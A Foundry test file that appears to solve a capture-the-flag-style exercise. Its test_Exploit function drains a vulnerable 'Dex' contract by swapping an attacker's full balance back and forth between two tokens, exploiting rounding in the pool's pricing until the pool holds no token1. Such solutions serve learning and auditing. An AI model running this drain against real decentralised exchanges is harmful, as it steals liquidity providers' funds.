    // SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import {Test, console} from "forge-std/Test.sol";
import {Dex, SwappableToken} from "../src/Dex.sol";
import "@openzeppelin/contracts/token/ERC20/IERC20.sol";

contract DexTest is Test {
    SwappableToken public swappabletoken1;
    SwappableToken public swappabletoken2;
    Dex public dex;
    address attacker = makeAddr("attacker");

    function setUp() public {
        dex = new Dex();
        swappabletoken1 = new SwappableToken(address(dex), "Swap", "SW", 110);
        vm.label(address(swappabletoken1), "Token 1");
        swappabletoken2 = new SwappableToken(address(dex), "Swap", "SW", 110);
        vm.label(address(swappabletoken2), "Token 2");
        dex.setTokens(address(swappabletoken1), address(swappabletoken2));

        dex.approve(address(dex), 100);
        dex.addLiquidity(address(swappabletoken1), 100);
        dex.addLiquidity(address(swappabletoken2), 100);

        vm.label(attacker, "Attacker");

        // Set up the attacker with some initial balance
        swappabletoken1.transfer(attacker, 10);
        swappabletoken2.transfer(attacker, 10);
    }

    function test_Exploit() public {
        vm.startPrank(attacker);

        swappabletoken1.approve(address(dex), type(uint256).max);
        swappabletoken2.approve(address(dex), type(uint256).max);

        address from = address(swappabletoken1);
        address to = address(swappabletoken2);

        while (swappabletoken1.balanceOf(address(dex)) > 0) {
            uint256 attackerBalance = IERC20(from).balanceOf(attacker);
            uint256 dexBalance = IERC20(from).balanceOf(address(dex));

            uint256 amount = attackerBalance;
            if (amount > dexBalance) {
                amount = dexBalance;
            }

            dex.swap(from, to, amount);

            (from, to) = (to, from);
        }

        vm.stopPrank();

        assertEq(swappabletoken1.balanceOf(address(dex)), 0, "Dex Token1 should be drained");
    }
}
